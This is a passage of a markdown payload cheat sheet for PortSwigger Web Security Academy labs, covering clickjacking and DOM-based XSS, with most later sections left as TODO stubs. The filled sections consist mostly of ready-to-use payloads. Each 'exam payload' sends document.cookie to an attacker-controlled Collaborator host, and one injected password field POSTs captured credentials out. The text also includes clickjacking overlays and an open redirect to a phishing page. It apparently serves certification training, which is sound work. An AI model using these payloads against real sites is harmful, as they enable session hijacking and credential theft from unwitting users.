<iframe src="https://TARGET-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**Exam payload (Password Capture - stored XSS context):**

```html
<input name="username" id="username" autocomplete="username">
<input type="password" id="password" name="password" autocomplete="password" onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR.oastify.com',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```
> Deliver via clickjacking: frame the page with the stored XSS, overlay a "Login" decoy over the injected password field.

---

### Lab: Multistep clickjacking

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.5; z-index: 2; }
  .step1 { position: absolute; top: 515px; left: 45px; z-index: 1; }
  .step2 { position: absolute; top: 310px; left: 200px; z-index: 1; }
</style>
<div class="step1">CLICK ME FIRST</div>
<div class="step2">CLICK ME NEXT</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account"></iframe>
```
> **Exam tip:** For multistep, consider delivering two separate exploits via exploit server (first click navigates to confirmation page, second exploit targets that page).

---

### Clickbandit Workflow (Exam Standard)

1. In Burp Proxy/Target, find the request for the target page (e.g., `/my-account`).
2. Right-click → **Engagement tools → Clickbandit**.
3. In the Clickbandit tab, the page loads in an iframe. Click the target button (delete, submit, confirm).
4. Clickbandit auto-calculates positioning and generates HTML.
5. Click **Copy HTML** → paste into exploit server → **Store** → **Deliver to victim**.

---

### Quick Reference: Clickjacking Checklist for Exam

| Check | Action |
| :-- | :-- |
| `X-Frame-Options` header? | If `DENY`/`SAMEORIGIN` → not frameable. If missing → proceed. |
| CSP `frame-ancestors`? | If `'none'`/`'self'` → not frameable. If missing/permissive → proceed. |
| Frame buster script? | Search for `top.location`, `self != top`. If present → use `sandbox="allow-forms"`. |
| Prefilled GET params? | Test `?email=`, `?name=`, `?returnPath=`. Use in iframe URL. |
| Sensitive action? | Delete account, change email/password, add admin, transfer funds. |
| DOM XSS in framed page? | Combine: iframe URL carries XSS payload, click triggers it. |
| CSRF token present? | Irrelevant for clickjacking (request is same-origin). |
| SameSite cookies? | Irrelevant for clickjacking (iframe is same-origin for cookie purposes). |

## DOM-Based Vulnerabilities {#dom-based-vulnerabilities}

Payloads collected from PortSwigger Web Security Academy DOM-based vulnerability labs. Each lab below includes the basic proof-of-concept payload and the exam-ready variant with cookie exfiltration.

### Lab: DOM XSS using web messages

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie>','*')">
```

- The `postMessage` event listener writes `e.data` directly to `innerHTML` without origin verification. Send an `<img>` with `onerror` handler via `postMessage` from an iframe.

**Variants:**

```html
<!-- SVG alternative -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<svg onload=print()>','*')">

<!-- If target checks origin, match it exactly -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','https://YOUR-LAB-ID.web-security-academy.net')">
```

---

### Lab: DOM XSS using web messages and a JavaScript URL

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie//http:','*')">
```

- The sink checks for `http:` or `https:` in the message via `indexOf()`. A `javascript:` URL containing `//http:` as a comment bypasses the check. The `//` comments out the rest of the line.

**Alternative bypasses:**

```html
<!-- Using https: instead -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//https:','*')">

<!-- URL-encoded for location= delivery -->
<script>
location = 'https://exploit-YOUR-ID.exploit-server.net/exploit?payload=<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage(%27javascript:print()//http:%27,%27*%27)">';
</script>
```

---

### Lab: DOM XSS using web messages and JSON.parse

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:print()"}', '*');
  }
</script>
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie"}', '*');
  }
</script>
```

- The `load-channel` case assigns `d.url` directly to `iframe.src`. Send valid JSON with `type: "load-channel"` and a `javascript:` URL as the `url` value.

---

### Lab: DOM-based open redirection

**Payloads**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/
```

**Exam payload (chain with XSS on exploit server):**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/?xss=<script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- The `onclick` handler extracts everything after `url=` via regex and sets `location.href`. No domain validation. Deliver the crafted URL to the victim; when they click "Back to Blog", they redirect to your exploit server.

**Variants:**

```text
# Hash-based (client-side only, no server log)
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4#url=https://exploit-YOUR-ID.exploit-server.net/

# Direct phishing page
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://phishing-site.com/login
```

---

### Lab: DOM-based cookie manipulation

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

- Two-step exploit: (1) First iframe loads a product page with XSS payload in query string → vulnerable script writes full `window.location` into `lastViewedProduct` cookie. (2) `onload` redirects to home page where the cookie is reflected unsanitized → XSS fires.

**Alternative (from lab instance):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=2&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

---

### Additional DOM XSS Labs (Quick Reference)

#### Lab: DOM XSS in `document.write` sink using `location.search`

**Payloads**

```html
"><script>alert(1)</script>
```

**Exam payload:**

```html
"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- Input lands inside `img src` attribute in `document.write` — close the attribute and tag with `">`.

---

#### Lab: DOM XSS in `innerHTML` sink using `location.search`

**Payloads**

```html
<img src=1 onerror=alert(1)>
```

**Exam payload:**

```html
<img src=1 onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">
```

- `innerHTML` never executes `<script>` — always use an event handler such as `onerror`.

---

#### Lab: DOM XSS in jQuery anchor `href` attribute sink using `location.search`

**Payloads**

```javascript
javascript:alert(document.cookie)
```

**Exam payload:**

```javascript
javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- Fires when the victim clicks the back link — `href` is fully attacker-controlled.

---

#### Lab: DOM XSS in jQuery selector sink using `hashchange` event

**Payloads**

```html
<iframe src="https://TARGET/#" onload="this.src+='<img src=1 onerror=print()>'">
```

**Exam payload:**

```html
<iframe src="https://TARGET/#" onload="document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie">
```

- The hash must change *after* page load, so the iframe's `onload` appends the payload.

## Cross-Origin Resource Sharing (CORS) {#cross-origin-resource-sharing-cors}

> **TODO** - add Cross-Origin Resource Sharing (CORS) payloads.

## XML External Entity (XXE) Injection {#xml-external-entity-xxe-injection}

> **TODO** - add XML External Entity (XXE) Injection payloads.

## SSRF {#ssrf}

> **TODO** - add SSRF payloads.

## HTTP Request Smuggling {#http-request-smuggling}

> **TODO** - add HTTP Request Smuggling payloads.

## OS Command Injection {#os-command-injection}

> **TODO** - add OS Command Injection payloads.

## Path Traversal {#path-traversal}

> **TODO** - add Path Traversal payloads.

## Access Control Vulnerabilities {#access-control-vulnerabilities}

> **TODO** - add Access Control Vulnerabilities payloads.

## Authentication {#authentication}

> **TODO** - add Authentication payloads.

## WebSockets {#websockets}

> **TODO** - add WebSockets payloads.

## Web Cache Poisoning {#web-cache-poisoning}

> **TODO** - add Web Cache Poisoning payloads.

## Insecure Deserialization {#insecure-deserialization}

> **TODO** - add Insecure Deserialization payloads.

## Information Disclosure {#information-disclosure}

> **TODO** - add Information Disclosure payloads.

## Business Logic Vulnerabilities {#business-logic-vulnerabilities}

> **TODO** - add Business Logic Vulnerabilities payloads.

## HTTP Host Header {#http-host-header}

> **TODO** - add HTTP Host Header payloads.

## OAuth {#oauth}

> **TODO** - add OAuth payloads.

## File Upload Vulnerabilities {#file-upload-vulnerabilities}

> **TODO** - add File Upload Vulnerabilities payloads.

## JWT {#jwt}

> **TODO** - add JWT payloads.

## Prototype Pollution {#prototype-pollution}

> **TODO** - add Prototype Pollution payloads.

## GraphQL API Vulnerabilities {#graphql-api-vulnerabilities}

> **TODO** - add GraphQL API Vulnerabilities payloads.

## Race Conditions {#race-conditions}

> **TODO** - add Race Conditions payloads.

## NoSQL Injection {#nosql-injection}

> **TODO** - add NoSQL Injection payloads.

## API Testing {#api-testing}

> **TODO** - add API Testing payloads.

## Web Cache Deception {#web-cache-deception}

> **TODO** - add Web Cache Deception payloads.

## Essential Skills {#essential-skills}

> **TODO** - add Essential Skills payloads.